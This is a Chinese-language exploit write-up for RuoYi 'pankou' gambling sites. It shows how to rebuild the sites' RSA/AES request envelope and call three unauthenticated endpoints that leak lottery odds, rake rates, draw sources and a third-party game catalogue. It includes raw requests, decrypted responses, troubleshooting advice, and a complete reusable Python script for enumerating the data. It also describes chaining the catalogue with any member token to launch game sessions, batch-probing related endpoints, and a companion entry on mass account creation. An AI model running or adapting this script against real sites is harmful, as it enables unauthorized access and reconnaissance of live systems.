# RuoYi-pankou /colorful/* + /pggame/games 未授权读取彩种运营配置与三方游戏目录

## 0. 一句话
匿名（零 token / 零 Cookie）POST `/ruoyi-pankou/colorful/getColorful`（明文 `{"czbh":"<彩种编号>"}`）、
`/ruoyi-pankou/colorful/list`（明文 `{}`）、`/ruoyi-pankou/pggame/games`（明文 `{}`），
即返回彩种完整运营配置 / 全部 11 个彩种 / 177 条三方游戏目录。服务端完全不校验 token。

## 1. 适用指纹 / 前置
- 站点为 RuoYi 系「盘口」博彩站：Vite 打包（`/static/js/index-<hash>.js`），API 前缀 `/ruoyi-pankou`
  （前端 bundle 里 `grep -o 'baseURL:"[^"]*"'` 可确认）。
- 所有 POST 走自定义加密封信（见第 2 节），公钥硬编码在前端 bundle 中，不构成门槛。
- 相关同族端点（同一网关、同一信封）：`/colorful/getColorful`、`/colorful/list`、`/pggame/games`、
  `/pggame/launch`（需 token）、`/bettype/list`、`/kjrecord/list`、`/pkuser/getInfo`、`/recharge/list`。
  实测同批 43 个接口匿名均为 401，只有 colorful/getColorful、colorful/list、pggame/games 漏鉴权。
- Cloudflare 前置时 curl 需 `-k`；本机有系统代理时必须 `--noproxy '*'` / `requests.Session.trust_env=False`。

## 2. 信封协议（照抄即可）
设 `fp = base64(rand16)`，`dp = base64(rand16)`：
- `encryptedKey = base64(RSA_PKCS1_v1_5(pub).encrypt(fp))` —— 注意被 RSA 加密的是 **base64 字符串**。
- `AES key = b64decode(fp)`（16B），`IV = b64decode(dp)`。
- `encryptedData = base64(AES-128-CBC-PKCS7(明文JSON, key, iv))`。
- 请求体：`{"encryptedKey": ..., "encryptedData": ..., "iv": dp}`。
- 响应：`{"encryptedResp": "<b64 AES-128-CBC 密文>"}`，用**同一** key/iv 解密；unpad 失败时 `rstrip(b"\x00")` 兜底。
- 每次请求重新生成 fp/dp，不能复用上一次的。
- 完整信封客户端（含注册/登录）见同族知识库条目 `ruoyi-pankou-register-captcha-ocr-mass-account`（id=1115），
  本条脚本是它的极简脱敏版。

## 3. 复现（原始请求 / 回显）

### 3.1 请求（无 token、无 Cookie）
```
POST /ruoyi-pankou/colorful/getColorful HTTP/1.1
Host: <TARGET>
Content-Type: application/json
Accept: application/json, text/plain, */*
Origin: https://<TARGET>

{"encryptedKey":"<base64(RSA_PKCS1v15(base64(随机16B)))>",
 "encryptedData":"<base64(AES-128-CBC({"czbh":"1"}, aeskey, iv))>",
 "iv":"<base64(随机16B)>"}
```
明文：`{"czbh":"1"}` —— 仅此而已（无任何 token 字段）。

### 3.2 回显
```
HTTP/1.1 200 OK
Content-Type: application/json

{"encryptedResp":"<AES-128-CBC 密文>"}
```
解密后：
```json
{
  "code": "200",
  "msg": "处理成功",
  "success": true,
  "data": {
    "id": 8,
    "czbh": "1",
    "czmc": "新澳门六合彩",
    "expect": "2026314",
    "kjsj": "2026-11-10 21:32:00",
    "dqsj": "2026-11-10 17:42:09",
    "kjurl": "https://<上游开奖数据源域名>/api/<彩种>",
    "ljurl": "https://<跳转域名>",
    "tsbl": 0.01,
    "yjts": 0.007,
    "ejts": 0.003,
    "sjts": 0.003,
    "fksj": 1020,
    "xzrule": "<p>...玩法规则 HTML...</p>"
  }
}
```
字段含义（按站内命名推断，实测值如上）：
- `czbh/czmc`：彩种编号 / 名称
- `expect`：服务端**实时计算**的当前期号（非静态配置，说明业务逻辑被执行）
- `kjsj/dqsj`：开奖时间 / 当前服务器时间（可用于校时与判断封盘窗口）
- `kjurl/ljurl`：上游官方开奖数据源地址、跳转域名
- `tsbl/yjts/ejts/sjts`：赔率/抽水比例（总/一级/二级/三级）
- `fksj`：封盘秒数（本例 1020s）
- `xzrule`：玩法规则富文本

`czbh` 逐个换值即可枚举全部彩种（实测 1、2、3、24 各自返回对应盘口；不存在的编号回 400/500）。
也可直接用 `colorful/list` 一次拿全（见第 8 节）。

## 4. 判据（三条全过才算成立）
1. **匿名可取**：不带 token、不带 Cookie，`code=="200" && success==true`，data 里有 `czmc/expect/kjsj/kjurl`。
2. **服务端不校验 token（关键反证）**：明文里加
   `"token":"admin"`、`""`、`"null"`、`"0"`、伪造 JWT、甚至 `["1"]`，
   解出来的 data 与不加 token **完全一致** → 排除「仅空 token 放行」「只校验 token 存在性」等误判。
3. **同站对照 401**：同一信封调
   `/pkuser/getInfo`（明文 `{}`）、`/bettype/list`、`/kjrecord/list`、`/recharge/list`
   → 均回 `{"code":"401","msg":"登录失败","success":false}`。
   对照正常而目标接口 200，才能定性为「单点鉴权遗漏」，否则是全站放行（定性不同，别混写）。

## 5. 影响面（为何值得记录）
- 只读、无副作用，可安全反复调用，适合作为这类站点的**低风险定性入口**（先确认信封还原成功、站点可通）。
- 泄露全部彩种的盘口参数：抽水/赔率体系、封盘与开奖间隔 → 结合上游开奖源可精确复算赔率与开盘时间窗口。
- `kjurl` 给出上游开奖数据源，`ljurl` 给出同团伙跳转域名，是**资产测绘/同族站扩展**的线索。
- `/pggame/games` 免费给出 177 条三方游戏三要素（gameCode/platType/ingress），配合任意一个会员 token
  可直接 `/pggame/launch` 开指定游戏会话 —— 把「游戏管理」表的选品/上架决策直接暴露并可直接消费。
- 不含用户数据、不含密钥；但它是"该站业务接口未做统一鉴权"的直接证据，同一 `/ruoyi-pankou`
  前缀下值得继续按只读接口清单批量对拍 401/200。

## 6. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 但 body 是 HTML 或空 | 命中代理页 / Cloudflare 挑战 → `requests.Session.trust_env=False`，curl `--noproxy '*'`；必要时 `--resolve` 直连源站 |
| `encryptedResp` 解不开（padding error / 乱码） | key/iv 用了**上一次**请求的 fp/dp；或服务端未 PKCS7 pad → `pt.rstrip(b"\x00")` 兜底 |
| 解出明文但中文乱码 | 请求体明文 `json.dumps(..., ensure_ascii=False)`，解码用 `utf-8` |
| `code=400/500` | `czbh` 不存在；先打 `/colorful/list` 拿全表编号，再单独取目标彩种 |
| 全部接口都 200 | 站点整体裸奔，非本条场景；请另立条目，不要把本条当"鉴权遗漏"报 |
| RSA 加密报长度错误 | 被加密的是 base64 字符串而不是 16 字节原始 key；公钥需 PEM/DER 正确导入（RSA-2048） |

## 7. 可复用脚本（极简版）
```python
#!/usr/bin/env python3
# RuoYi-pankou /ruoyi-pankou/colorful/getColorful 未授权读取（零 token / 零 Cookie）
# 用法: python3 pankou_getcolorful_unauth.py https://TARGET [1,2,3,24]
import sys, json, base64, os, urllib3, requests
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5, AES
from Crypto.Util.Padding import pad, unpad
urllib3.disable_warnings()

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://TARGET").rstrip("/")
API  = BASE + "/ruoyi-pankou"
CZBH = (sys.argv[2] if len(sys.argv) > 2 else "1").split(",")

# 从前端 bundle 提取（grep 'MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A' 附近的常量）
PUB = """-----BEGIN PUBLIC KEY-----
<PUBKEY_FROM_FRONTEND_BUNDLE>
-----END PUBLIC KEY-----"""
KEY = RSA.importKey(PUB)

def enc(obj):
    fp = base64.b64encode(os.urandom(16)).decode()
    dp = base64.b64encode(os.urandom(16)).decode()
    k, iv = base64.b64decode(fp), base64.b64decode(dp)
    plain = json.dumps(obj, ensure_ascii=False, separators=(",", ":"))
    data = base64.b64encode(AES.new(k, AES.MODE_CBC, iv).encrypt(pad(plain.encode(), 16))).decode()
    ek   = base64.b64encode(PKCS1_v1_5.new(KEY).encrypt(fp.encode())).decode()
    return {"encryptedKey": ek, "encryptedData": data, "iv": dp}, k, iv

def dec(j, k, iv):
    if isinstance(j, dict) and "encryptedResp" in j:
        j = j["encryptedResp"]
    if not isinstance(j, str):
        return j
    pt = AES.new(k, AES.MODE_CBC, iv).decrypt(base64.b64decode(j))
    try:
        pt = unpad(pt, 16)
    except Exception:
        pt = pt.rstrip(b"\x00")
    return json.loads(pt.decode("utf-8", "replace"))

def post(path, obj):
    s = requests.Session(); s.trust_env = False
    body, k, iv = enc(obj)
    h = {"Content-Type": "application/json",
         "Accept": "application/json, text/plain, */*",
         "Origin": BASE, "Referer": BASE + "/",
         "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"}
    r = s.post(API + path, json=body, headers=h, verify=False, timeout=25)
    return r.status_code, dec(r.json(), k, iv)

if __name__ == "__main__":
    for cz in CZBH:
        st, d = post("/colorful/getColorful", {"czbh": str(cz)})   # 注意: 故意不带 token
        data = (d or {}).get("data") or {}
        print(f"[czbh={cz}] HTTP {st} code={d.get('code') if isinstance(d, dict) else '?'} "
              f"czmc={data.get('czmc')} expect={data.get('expect')} kjsj={data.get('kjsj')} "
              f"kjurl={data.get('kjurl')}")
    # 对照组：应回 code=401
    st, d = post("/pkuser/getInfo", {})
    print("[control /pkuser/getInfo]", st, d)

    # ---- 扩展：全量彩种 / 全量游戏目录（同样不带 token）----
    st, d = post("/colorful/list", {})                 # -> data: 11 个彩种对象
    rows = (d or {}).get("data") or []
    print(f"[colorful/list] HTTP {st} n={len(rows)}")
    for c in rows:
        print("   ", c.get("czbh"), c.get("czmc"), "tsbl=", c.get("tsbl"), "fksj=", c.get("fksj"))
    st, d = post("/pggame/games", {})                  # -> data: 177 条游戏
    games = (d or {}).get("data") or []
    print(f"[pggame/games] HTTP {st} n={len(games)}")
    for g in games[:5]:
        print("   ", g.get("platType"), g.get("gameCode"), g.get("ingress"), g.get("gameName"))
```
依赖：`pip install requests pycryptodome`。

## 8. 同族只读接口扩展（2026-11-10 复核）

### 8.1 `/ruoyi-pankou/colorful/list` —— 一次拿全 11 个彩种
明文 `{}`（无 token）→ HTTP 200，解密 `{"code":"200","success":true,"data":[ ...11 个对象... ]}`。
每个对象 37 字段，样例：
```json
{"czbh":"1","ywmc":"xmacaujc","czmc":"新澳门六合彩",
 "kjurl":"https://macaumarksix.com/api/macaujc2.com",
 "tsbl":0.01,"fksj":1020,
 "xzrule":"<p>…新澳门六合彩玩法规则…</p>"}
```
czbh→czmc 全表（实测）：
`1 新澳门六合彩 / 2 澳门三分六合彩 / 3 香港六合彩 / 4 老澳门六合彩 / 5 澳门赛车 /
6 十二生肖 / 7 澳门时时彩 / 9 加拿大28 / 14 澳门28 / 17 澳门快三 / 24 PG电子游戏`

单条取 `czbh=24` 回显（示例）：
`{"czbh":"24","czmc":"PG电子游戏","expect":"20261110373","kjsj":"2026-11-10 18:36:00",
"url":"https://<游戏封面图>/pg_<hash>.png","tsbl":0.006,"fksj":80,...}`

### 8.2 `/ruoyi-pankou/pggame/games` —— 177 条三方游戏目录
明文 `{}` → HTTP 200，`data` 长度 177，元素样例：
```json
{"platType":"pg","gameType":2,"gameCode":"2188765","ingress":"3",
 "ywmc":"Eureka Legends","gameName":"天才实验室","id":1975}
```

### 8.3 串联：games 目录 → `/pggame/launch` 开三方游戏会话
`/pggame/launch` 本身需要会员 token（不是未授权），但 games 目录免费给出 `gameCode/platType/ingress`
三要素，任意一个会员账号即可直接开指定游戏：
```
POST /ruoyi-pankou/pggame/launch            ← 带任意会员 token
{"gameCode":"2188765","platType":"pg","ingress":"3"}

→ 200 {"url":"https://<三方游戏会话域名>/<hash>.html"}
```
即：未授权目录 + 最低成本会员账号 = 完整三方游戏接入能力。

### 8.4 对照面扩大
同批 43 个 `/ruoyi-pankou` 接口在无 token 时均返回 401，仅 `colorful/getColorful`、
`colorful/list`、`pggame/games` 三类漏网 → 进一步确认是功能级鉴权遗漏，而非全站放行。